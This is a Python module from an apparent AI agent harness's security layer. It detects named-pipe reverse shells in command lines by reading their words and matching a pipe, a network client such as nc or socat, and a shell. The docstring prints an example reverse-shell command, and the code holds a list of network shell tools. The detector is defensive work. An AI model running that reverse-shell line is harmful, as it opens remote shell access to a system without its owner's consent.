"""The named-pipe reverse shell a command line sets up, read from the words a shell passes on.

A reverse shell over a named pipe needs three things on one command line: the pipe (``mkfifo``, or ``mknod`` with the
``p`` type), a network client that carries the shell's input and output (netcat, socat, telnet, openssl, ssh, or a
``telnet://`` URL), and a shell that reads the pipe. Each part stands in a command of its own (``mkfifo f; sh -i < f |
nc host port > f``), and the shell can be spelled in ways no pattern over the text tells apart: quoted, escaped, split
across quotes, held in a variable or run behind a prefix (``sudo``, ``busybox``). The words a shell passes on carry none
of those spellings, so the line is read by its words, the way ``inline_python`` reads ``python -c``:

- A program is named by the file it ends in, without a suffix: ``/usr/bin/nc.openbsd`` is ``nc``.
- A shell counts where a word names one, behind any prefix or as an argument (``busybox sh``), and where the program a
  prefix hands control to is a variable, whose name the words cannot say (``$s -i``). A variable in an argument does not
  count (``mkfifo "$FIFO"``).
- ``mknod`` makes a pipe only with the ``p`` type, which follows its name and options.
- The three parts are looked for across the commands of one line, and a heredoc a command only reads is cut first.

[INPUT]
- core.security.shell_command_lexer::read_commands (POS: Shared lexical layer of the shell command security checks; every reader of a command line agrees on its words)
- core.security.shell_operands::split_heredocs (POS: Shared reading of the file-naming words of a shell script)
- core.security.shell_wrapper_peel::SHELLS, program_index (POS: Shared reading of shell prefixes, the single home of the shell names and the prefix table)

[OUTPUT]
- NAMED_PIPE_REVERSE_SHELL: The refusal text of a named-pipe reverse shell.
- find_named_pipe_reverse_shell: The command line that sets up a named-pipe reverse shell, or ``None``.

[POS]
Word-level reader of the named-pipe reverse shell for the shell command analyzer, so the refusal judges what a shell runs
and not how a command line is spelled.
"""

from __future__ import annotations

from collections.abc import Iterable, Sequence
from typing import Final

from myrm_agent_harness.core.security.shell_command_lexer import read_commands
from myrm_agent_harness.core.security.shell_operands import split_heredocs
from myrm_agent_harness.core.security.shell_wrapper_peel import SHELLS, program_index

NAMED_PIPE_REVERSE_SHELL: Final = "Named-pipe reverse shell"

_NETWORK_CLIENTS: Final = frozenset({"nc", "ncat", "netcat", "socat", "telnet", "openssl", "ssh"})
_TELNET_URL: Final = "telnet://"
# ``eval`` runs the words it is given as a shell script, so it is a shell wherever it stands.
_SHELL_NAMES: Final = SHELLS | frozenset({"eval"})
# The ``mknod`` options that take the mode as the word after them; every other option is one word.
_MKNOD_VALUE_OPTIONS: Final = frozenset({"-m", "--mode"})


def _base(word: str) -> str:
    """The file name a word ends in, with its directories removed."""
    return word.rsplit("/", 1)[-1]


def _program_name(word: str) -> str:
    """The name a word names a program by: its file name without the suffix (``nc.openbsd`` is ``nc``)."""
    return _base(word).split(".", 1)[0]


def _creates_named_pipe(words: Sequence[str]) -> bool:
    """Whether the command makes a named pipe: ``mkfifo``, or ``mknod`` whose type word is ``p``."""
    for index, word in enumerate(words):
        name = _program_name(word)
        if name == "mkfifo":
            return True
        if name == "mknod":
            cursor = index + 1
            while cursor < len(words) and words[cursor].startswith("-"):
                cursor += 2 if words[cursor] in _MKNOD_VALUE_OPTIONS else 1
            # ``mknod NAME TYPE``: the word after the name is the type.
            if cursor + 1 < len(words) and words[cursor + 1] == "p":
                return True
    return False


def _is_network_client(word: str) -> bool:
    return _program_name(word) in _NETWORK_CLIENTS or word.startswith(_TELNET_URL)


def _runs_shell(words: Sequence[str]) -> bool:
    """Whether the command runs a shell: a shell name anywhere in it, or a program that is a variable."""
    if any(_program_name(word) in _SHELL_NAMES for word in words):
        return True
    if not words:
        return False
    # A variable in the file name of the program can hold any shell, so the program is read as a shell.
    program = _base(words[program_index(words)])
    return "$" in program or "`" in program


def find_named_pipe_reverse_shell(lines: Iterable[str]) -> str | None:
    """The first command line in *lines* that sets up a named-pipe reverse shell, or ``None``.

    *lines* are whole command lines: the line as written and each command line it hands to a shell
    (``command_readings(...).lines``). The bodies of the heredocs a command only reads are cut first, and the three
    parts are looked for across the commands of one line.
    """
    for line in lines:
        script, _data_bodies = split_heredocs(line)
        makes_pipe = carries_network = runs_shell = False
        for command in read_commands(script):
            makes_pipe = makes_pipe or _creates_named_pipe(command.words)
            carries_network = carries_network or any(map(_is_network_client, command.words))
            runs_shell = runs_shell or _runs_shell(command.words)
            if makes_pipe and carries_network and runs_shell:
                return " ".join(line.split())
    return None
